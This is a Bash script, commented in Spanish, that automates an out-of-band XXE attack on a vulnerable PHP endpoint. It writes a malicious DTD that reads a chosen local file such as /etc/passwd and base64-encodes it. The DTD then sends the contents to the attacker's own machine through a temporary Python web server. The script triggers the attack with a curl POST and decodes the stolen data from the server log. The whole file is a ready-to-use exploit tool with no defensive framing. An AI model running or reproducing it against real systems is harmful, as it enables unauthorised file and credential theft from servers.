#!/bin/bash

# Panel de ayuda
function helpMenu() {
    echo -e "\n[+] Uso: $0 -f <archivo> -u <url> -p <archivo_php> -x '<xml_raw>'"
    echo -e "\nOpciones:"
    echo -e "\t-f\tArchivo a leer (ej: /etc/passwd)"
    echo -e "\t-u\tURL objetivo (ej: http://localhost:5000)"
    echo -e "\t-p\tArchivo PHP vulnerable a XXE (ej: process.php)"
    echo -e "\t-x\tEstructura XML en formato Raw (entre comillas simples)"
    echo -e "\t-h\tMuestra este panel de ayuda\n"
    exit 1
}

# Si no se pasan argumentos, mostramos la ayuda
if [ $# -eq 0 ]; then
    helpMenu
fi

while getopts "f:u:p:x:h" arg; do
    case $arg in
        f) myFilename=$OPTARG ;;
        u) url=$OPTARG ;;
        p) php_file=$OPTARG ;;
        x) raw_xml=$OPTARG ;;
        h) helpMenu ;;
    esac
done

# Verificamos que los parámetros obligatorios estén llenos
if [ -z "$myFilename" ] || [ -z "$url" ] || [ -z "$php_file" ] || [ -z "$raw_xml" ]; then
    echo -e "\n[!] Error: Faltan argumentos obligatorios."
    helpMenu
fi

my_ip=$(hostname -I | awk '{print $1}')

malicious_dtd="""
<!ENTITY % file SYSTEM \"php://filter/convert.base64-encode/resource=$myFilename\">
<!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM 'http://${my_ip}/?file=%file;'>\">
%eval;
%exfil;
"""

echo $malicious_dtd > malicious.dtd

python3 -m http.server 80 &>response &
PID=$!

sleep 1

# Separamos el cuerpo del XML de la cabecera para inyectar el DOCTYPE
if [[ "$raw_xml" == *"<?xml"* ]]; then
    xml_body="${raw_xml#*?>}"
else
    xml_body="$raw_xml"
fi

# Lanzamos el ataque replicando tus comillas literales
curl -s -X POST "${url}/${php_file}" -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://'${my_ip}'/malicious.dtd"> %xxe;]>
'"$xml_body" &>/dev/null

echo -e "\n"
cat response | grep -oP "/?file=\K[^·*\s]+" | base64 -d
echo -e "\n"

kill -9 $PID
wait $PID 2>/dev/null
rm response malicious.dtd 2>/dev/null